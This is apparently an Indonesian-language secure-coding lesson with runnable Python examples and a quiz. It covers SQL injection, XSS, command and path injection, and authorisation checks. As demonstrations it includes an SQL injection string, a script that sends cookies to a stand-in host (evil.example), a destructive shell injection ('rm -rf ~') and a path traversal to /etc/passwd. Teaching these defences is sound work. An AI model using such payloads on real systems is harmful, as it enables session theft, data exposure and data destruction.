---
title: Injeksi dan celah web lainnya
minutes: 30
summary: SQL injection ditunjukkan pada database sungguhan dan diperbaiki dengan parameter, cross-site scripting dan escaping, command dan path injection, serta memeriksa siapa boleh melakukan apa di setiap request.
---

## SQL injection

**Injeksi** terjadi ketika input ditempelkan ke kode yang dijalankan sistem lain, sehingga input bisa mengubah kodenya. Kasus klasiknya adalah SQL yang dibuat dengan format string. Pemeriksaan login ini memakai database SQLite sungguhan:

```python run
import sqlite3

db = sqlite3.connect(":memory:")
db.execute("CREATE TABLE users (name TEXT, password_hash TEXT, is_admin INTEGER)")
db.executemany("INSERT INTO users VALUES (?, ?, ?)", [("ana", "x1", 0), ("admin", "z9", 1)])

def find_user_unsafe(name):
    query = f"SELECT name, is_admin FROM users WHERE name = '{name}'"
    print("runs:", query)
    return db.execute(query).fetchall()

print(find_user_unsafe("ana"))
print(find_user_unsafe("nobody' OR '1'='1"))
```
```output
runs: SELECT name, is_admin FROM users WHERE name = 'ana'
[('ana', 0)]
runs: SELECT name, is_admin FROM users WHERE name = 'nobody' OR '1'='1'
[('ana', 0), ('admin', 1)]
```

Tanda kutip di input mengakhiri teksnya, dan `OR '1'='1'` membuat kondisinya benar untuk setiap baris: penyerang melihat semua pengguna, termasuk admin. Dengan input lain mereka bisa mengubah atau menghapus data.

## Solusinya: parameter

Jangan pernah membangun SQL dari input. Pakai **parameter** (`?` di sqlite3, `%s` atau `:name` di tempat lain): query dan nilainya dikirim ke database secara terpisah, dan sebuah nilai tidak akan pernah menjadi kode.

```python run
import sqlite3

db = sqlite3.connect(":memory:")
db.execute("CREATE TABLE users (name TEXT, password_hash TEXT, is_admin INTEGER)")
db.executemany("INSERT INTO users VALUES (?, ?, ?)", [("ana", "x1", 0), ("admin", "z9", 1)])

def find_user(name):
    return db.execute("SELECT name, is_admin FROM users WHERE name = ?", (name,)).fetchall()

print(find_user("ana"))
print(find_user("nobody' OR '1'='1"))
```
```output
[('ana', 0)]
[]
```

Input yang sama sekarang hanya nama aneh yang tidak cocok dengan siapa pun. ORM dan query builder memakai parameter untukmu.

## Cross-site scripting (XSS)

Kesalahan yang sama di HTML: komentar berisi `<script>` ditampilkan di halaman sebagai bagian dari halaman, dan browser menjalankannya, dengan akses ke sesi pengunjung. Solusinya adalah **escape** teks sebelum dimasukkan ke HTML, sehingga `<` menjadi `&lt;` dan ditampilkan, bukan dijalankan.

```python run
import html

comment = 'Nice! <script>fetch("https://evil.example/?c=" + document.cookie)</script>'
print("<p>" + comment + "</p>")               # tidak aman: browser akan menjalankan script-nya
print("<p>" + html.escape(comment) + "</p>")  # aman: ditampilkan sebagai teks
```
```output
<p>Nice! <script>fetch("https://evil.example/?c=" + document.cookie)</script></p>
<p>Nice! &lt;script&gt;fetch(&quot;https://evil.example/?c=&quot; + document.cookie)&lt;/script&gt;</p>
```

Template engine dan framework seperti React melakukan escape secara bawaan; bahayanya ada di tempat yang mematikannya (`innerHTML`, `dangerouslySetInnerHTML`, `|safe`).

## Perintah dan path

Input yang ditempelkan ke perintah shell bisa menjalankan perintah lain (`; rm -rf ~`): kirim argumen sebagai list, jangan lewat string shell. Input yang dipakai sebagai nama file bisa keluar dari foldernya dengan `../`:

```python run
from pathlib import PurePosixPath

UPLOADS = PurePosixPath("/srv/uploads")

def safe_path(name):
    parts = []
    for p in (UPLOADS / name).parts:
        if p == "..":
            parts = parts[:-1]          # yang akan dilakukan sistem operasi
        else:
            parts.append(p)
    resolved = PurePosixPath(*parts)
    if UPLOADS not in resolved.parents:
        raise ValueError(f"ditolak: {name!r} keluar dari folder uploads")
    return resolved

print(safe_path("photo.png"))
try:
    print(safe_path("../../etc/passwd"))
except ValueError as e:
    print(e)
```
```output
/srv/uploads/photo.png
ditolak: '../../etc/passwd' keluar dari folder uploads
```

## Siapa boleh melakukan apa

Banyak kebocoran nyata sama sekali tidak canggih: halaman memeriksa bahwa kamu sudah login, tetapi tidak memeriksa bahwa pesanan yang kamu minta adalah **milikmu**, sehingga mengubah `/orders/41` menjadi `/orders/42` menampilkan pesanan orang lain. Periksa **otorisasi** di server, di setiap request, untuk setiap objek.

<!-- quiz -->
1. Kenapa `f"... WHERE name = '{name}'"` memungkinkan SQL injection?
   - [x] Input menjadi bagian dari kode SQL, jadi tanda kutip di dalamnya bisa mengubah query
   - [ ] f-string lambat
   - [ ] SQLite punya bug
   > Mencampur kode dan data membuat data bisa bertindak sebagai kode.
2. Apa yang memperbaiki SQL injection?
   - [ ] Menghapus kata OR dari input
   - [x] Parameter query, yang mengirim nilai terpisah dari query
   - [ ] Meng-hash query-nya
   > Dengan parameter, sebuah nilai tidak akan pernah menjadi kode.
3. Bagaimana cara menampilkan komentar pengguna dengan aman di HTML?
   - [x] Escape komentarnya, sehingga karakter seperti `<` ditampilkan, bukan ditafsirkan
   - [ ] Hapus kata script
   - [ ] Tampilkan dengan huruf tebal
   > Escaping mengubah markup menjadi teks biasa.
4. Seorang pengguna membuka `/invoices/1002` dan melihat tagihan pelanggan lain. Apa yang kurang?
   - [ ] Enkripsi
   - [x] Pemeriksaan di server bahwa tagihan itu milik pengguna yang sedang login
   - [ ] Token sesi yang lebih panjang
   > Sudah login tidak sama dengan boleh melihat setiap objek.
<!-- /quiz -->
